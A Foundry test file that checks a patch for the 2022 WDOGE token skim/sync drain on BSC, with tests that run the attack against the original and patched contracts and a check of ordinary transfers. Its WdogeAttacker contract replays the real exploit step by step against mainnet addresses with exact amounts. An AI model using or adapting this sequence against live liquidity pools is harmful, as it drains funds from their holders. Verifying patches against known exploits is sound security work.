// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";

// Patch verification for the WDOGE (Wiener Doge, BSC, Apr 2022) skim/sync drain.
//
// The fix (patch/fix.diff): WDOGE's taxed _transfer debits the sender
// `amount - tokensToBurn` and lets _burn take the remaining 4%, so a sender's
// balance falls by exactly `amount` (before: `amount` + another 4% burnt from
// the sender). The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/WDOGE.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-04-Wdoge_exp --match-path test/Wdoge_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Like constant WDOGE = IERC20Like(0x46bA8a59f4863Bd20a066Fd985B163235425B5F9);
address constant WDOGE_WBNB = 0xB3e708a6d1221ed7C58B88622FDBeE2c03e4DB4d; // token0 = WDOGE, token1 = WBNB
address constant BUSDT_WBNB = 0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE;

/// The DeFiHackLabs attack from test/Wdoge_exp.sol (testExploit + pancakeCall), moved into
/// its own contract so it can run against both versions. Calls and constants are unchanged.
contract WdogeAttacker {
    function run() external {
        IPair(BUSDT_WBNB).swap(0, 2900 ether, address(this), "0x");
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        WBNB.transfer(WDOGE_WBNB, 2900 ether);
        IPair(WDOGE_WBNB).swap(6_638_066_501_837_822_413_045_167_240_755, 0, address(this), "");
        WDOGE.transfer(WDOGE_WBNB, 5_532_718_068_557_297_916_520_398_869_451);
        IPair(WDOGE_WBNB).skim(address(this));
        IPair(WDOGE_WBNB).sync();
        WDOGE.transfer(WDOGE_WBNB, 4_466_647_961_091_568_568_393_910_837_883);
        IPair(WDOGE_WBNB).swap(0, 2_978_658_352_619_485_704_640, address(this), "");
        WBNB.transfer(BUSDT_WBNB, 2908 ether);
    }
}

contract WdogePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x46ba8a59f4863bd20a066fd985b163235425b5f9.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 17_248_705);
        vm.label(address(WDOGE), "WDOGE");
        vm.label(address(WBNB), "WBNB");
        vm.label(WDOGE_WBNB, "WDOGE/WBNB pair");
        vm.label(BUSDT_WBNB, "WBNB/BUSDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(WDOGE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (WdogeAttacker) {
        return new WdogeAttacker{salt: bytes32(uint256(0x5d06e))}();
    }

    /// Control: on the original WDOGE the attack drains WBNB from the WDOGE/WBNB pair.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(WDOGE_WBNB);
        WdogeAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(WDOGE_WBNB), 18);
        assertGt(profit, 70 ether, "vulnerable WDOGE: attacker should net > 70 WBNB");
        assertLt(WBNB.balanceOf(WDOGE_WBNB) + 70 ether, pairWbnbBefore, "pair should lose its WBNB");
    }

    /// The same attack against the patched WDOGE: the final swap fails the pair's K check,
    /// the whole flash swap unwinds and the pair keeps its WBNB and WDOGE.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(WDOGE_WBNB);
        uint256 pairWdogeBefore = WDOGE.balanceOf(WDOGE_WBNB);
        (uint112 r0, uint112 r1,) = IPair(WDOGE_WBNB).getReserves();
        WdogeAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes("Pancake: K"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WBNB", WBNB.balanceOf(WDOGE_WBNB), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains no WBNB");
        assertEq(WBNB.balanceOf(WDOGE_WBNB), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(WDOGE.balanceOf(WDOGE_WBNB), pairWdogeBefore, "pair keeps its WDOGE");
        (uint112 r0After, uint112 r1After,) = IPair(WDOGE_WBNB).getReserves();
        assertEq(r0After, r0, "WDOGE reserve unchanged");
        assertEq(r1After, r1, "WBNB reserve unchanged");
    }

    /// The step the attack relied on: skim() of a donated surplus. Patched, the pair pays out
    /// exactly the surplus, so its balance is back at the reserve and sync() changes nothing.
    function test_patched_skimLeavesReserveIntact() public {
        _applyPatch();
        (uint112 r0,,) = IPair(WDOGE_WBNB).getReserves();
        IPair(WDOGE_WBNB).skim(address(this)); // clear any pre-existing surplus (reflections)
        assertEq(WDOGE.balanceOf(WDOGE_WBNB), r0, "no surplus after skim");

        // Buy WDOGE honestly so this contract holds some.
        address alice = makeAddr("alice");
        deal(address(WBNB), alice, 1 ether);
        vm.startPrank(alice);
        WBNB.transfer(WDOGE_WBNB, 1 ether);
        (uint112 a0, uint112 a1,) = IPair(WDOGE_WBNB).getReserves();
        uint256 out = (1 ether * 9975 * uint256(a0)) / (uint256(a1) * 10000 + 1 ether * 9975);
        uint256 pairWdogeBefore = WDOGE.balanceOf(WDOGE_WBNB);
        IPair(WDOGE_WBNB).swap(out, 0, alice, "");
        assertEq(pairWdogeBefore - WDOGE.balanceOf(WDOGE_WBNB), out, "pair pays exactly amountOut");

        // Donate WDOGE to the pair, then skim it back out and sync.
        uint256 donation = WDOGE.balanceOf(alice) / 2;
        WDOGE.transfer(WDOGE_WBNB, donation);
        vm.stopPrank();
        (uint112 s0,,) = IPair(WDOGE_WBNB).getReserves();
        assertGt(WDOGE.balanceOf(WDOGE_WBNB), s0, "donation creates a surplus");
        IPair(WDOGE_WBNB).skim(address(this));
        assertEq(WDOGE.balanceOf(WDOGE_WBNB), s0, "skim leaves exactly the reserve");
        IPair(WDOGE_WBNB).sync();
        (uint112 t0,,) = IPair(WDOGE_WBNB).getReserves();
        assertEq(t0, s0, "sync does not shrink the WDOGE reserve");
    }

    /// An ordinary taxed transfer still works: the sender pays exactly `amount`, the recipient
    /// gets 90% (plus its redistribution share), and 4% leaves the total supply as before.
    function test_patched_transferChargesExactlyAmount() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(WDOGE), alice, 1_000_000 ether);
        uint256 supplyBefore = WDOGE.totalSupply();
        uint256 amount = 100_000 ether;

        vm.prank(alice);
        WDOGE.transfer(bob, amount);

        assertEq(WDOGE.balanceOf(alice), 1_000_000 ether - amount, "sender pays exactly amount");
        // 90% plus possibly a small share of the 4% redistribution (bob is a holder by then).
        assertGe(WDOGE.balanceOf(bob), (amount * 90) / 100, "recipient gets at least 90%");
        assertLe(WDOGE.balanceOf(bob), (amount * 94) / 100, "recipient gets at most 94%");
        assertEq(supplyBefore - WDOGE.totalSupply(), (amount * 4) / 100, "4% burnt");
    }
}
